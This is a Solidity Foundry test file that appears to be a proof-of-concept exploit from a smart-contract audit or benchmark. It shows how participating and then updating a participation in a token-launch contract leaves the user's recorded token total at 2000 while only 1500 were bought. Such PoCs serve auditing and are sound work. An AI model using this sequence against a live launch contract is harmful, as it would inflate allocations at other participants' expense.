// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_175_L00_r4 is ExhibitHarness {
    bytes32 internal constant ATTACK_GROUP_ID = keccak256("attack-group");
    bytes32 internal constant ATTACK_USER_ID = keccak256("attack-user");
    bytes32 internal constant ATTACK_PART_1 = keccak256("attack-part-1");
    bytes32 internal constant ATTACK_PART_2 = keccak256("attack-part-2");

    function exploit() internal override {
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _measureToken(address(currency));
        _protocol(address(launch));
        _impact("token_decimals", 18);

        _createAttackGroup();
        _fundAttacker(attacker);

        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        vm.stopPrank();

        _participate(attacker);
        _updateIncrease(attacker);

        uint256 recorded = launch.getUserTokensByLaunchGroup(ATTACK_GROUP_ID, ATTACK_USER_ID);
        ParticipationInfo memory info = launch.getParticipationInfo(ATTACK_PART_2);

        // Actual purchased token amount is 1500e18, but the buggy accounting records 2000e18.
        assertEq(info.tokenAmount, 1500e18, "actual token amount");
        assertEq(recorded, 2000e18, "inflated recorded user tokens");
        assertGt(recorded, info.tokenAmount, "recorded exceeds actual");
    }

    function _createAttackGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({
            tokenPriceBps: 2 * 10 ** launch.tokenDecimals(),
            isEnabled: true
        });
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });

        vm.startPrank(manager);
        launch.createLaunchGroup(ATTACK_GROUP_ID, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _fundAttacker(address attacker) private {
        uint256 amount = 4000 * 10 ** launch.tokenDecimals();
        vm.prank(admin.addr);
        currency.transfer(attacker, amount);
    }

    function _participate(address attacker) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: ATTACK_GROUP_ID,
            launchParticipationId: ATTACK_PART_1,
            userId: ATTACK_USER_ID,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        launch.participate(req, sig);
    }

    function _updateIncrease(address attacker) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: ATTACK_GROUP_ID,
            prevLaunchParticipationId: ATTACK_PART_1,
            newLaunchParticipationId: ATTACK_PART_2,
            userId: ATTACK_USER_ID,
            userAddress: attacker,
            tokenAmount: 1500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }
}
